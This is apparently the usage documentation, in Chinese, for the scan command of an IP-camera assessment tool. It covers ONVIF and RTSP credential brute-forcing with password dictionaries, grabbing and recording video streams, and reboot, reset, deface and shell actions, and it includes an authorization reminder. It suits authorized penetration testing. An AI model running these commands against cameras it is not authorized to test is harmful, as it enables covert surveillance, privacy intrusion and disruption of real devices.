# scan — 完整评估：ONVIF 认证 → RTSP 认证 → 拉流/录像

`pwncamera scan <目标> [选项]` 是一次完整评估的入口。它按固定顺序推进，
每一步都能单独跳过：

1. **自检**：创建 `~/.pwncamera` 运行期目录、检查外部依赖（ffprobe/ffmpeg/ffplay）。
2. **缓存复用**：读取 `~/.pwncamera/cache/<host>.yaml`，有验证过的组合就先验一次。
3. **可达性**：ICMP 探测。摄像头常丢 ICMP，因此失败只提示、不中止。
4. **ONVIF**：端口/凭据组合认证，成功后枚举设备信息、账号、网络、配置档、流地址。
5. **RTSP**：确认端口 → 识别厂商 → 生成组合 → 并发爆破 → 通道枚举 → 拉流。

## 常用组合

    # 默认全流程（通用弱口令表）
    pwncamera scan 192.168.1.10

    # 已知 ONVIF 账号，只推口令
    pwncamera scan 192.168.1.10 -ou admin

    # 只测 RTSP，指定厂商与连接串
    pwncamera scan 192.168.1.10 --skip-onvif --vendor Hikvision -cn /Streaming/Channels/101

    # 找到流后直接录像（自动命名）
    pwncamera scan 192.168.1.10 --record auto

    # 大规模字典（并发 20，超时 15 秒）
    pwncamera scan 192.168.1.10 -u users.txt -p rockyou.txt --threads 20 --timeout 15

## 输出与排查

每一步都有编号与耗时，`-v` 展开判定依据：

    [*]  6/10 ONVIF 认证                 端口 × 账号 × 口令
    [.] 端口：80, 443, 8000, 8001, 8080
    [.] 凭据来源：知识库弱口令表
    [.] 组合数：5 端口 × 10 账号 × 10 口令，单次超时 3.5s
    [+]  6/10 ONVIF 认证                 admin:admin @ 8080  (3ms)

前缀：`[*]` 进行中 / `[+]` 成功 / `[!]` 警告 / `[-]` 失败 / `[~]` 跳过。

## 选项要点

- `-ou/-op`、`-u/-p` 都接受「字面值」或「文件路径」：文件逐行读取。
- 空字符串是合法凭据，代表匿名访问；直接省略则不尝试空口令。
- `--record`/`--snapshot` 的值写 `auto` 表示自动命名到 `~/.pwncamera/` 下。
- ONVIF 动作开关（`--reboot`/`--reset`/`--deface`/`--move`/`--shell`/`--undeface`）
  互斥，且不能与 `--skip-onvif` 同用；动作执行后不进入 RTSP 阶段。

## 退出码

| 码 | 含义 |
| --- | --- |
| 0 | 找到可用结果，或动作已受理 |
| 1 | 明确的失败（认证全败、无可用端口、依赖缺失） |
| 2 | 用户中止（CTRL-C） |

## 授权提醒

仅对**已获得书面授权**的目标执行。认证尝试会写入设备与防火墙日志，
重启/恢复出厂会导致真实业务中断。
